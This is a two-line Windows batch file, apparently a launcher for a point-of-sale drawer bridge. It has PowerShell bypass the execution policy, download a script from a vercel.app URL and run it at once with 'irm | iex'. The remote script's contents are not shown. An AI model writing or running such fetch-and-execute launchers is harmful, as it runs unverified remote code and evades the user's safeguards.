@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://apex-pos-six.vercel.app/drawer-bridge.ps1 | iex"
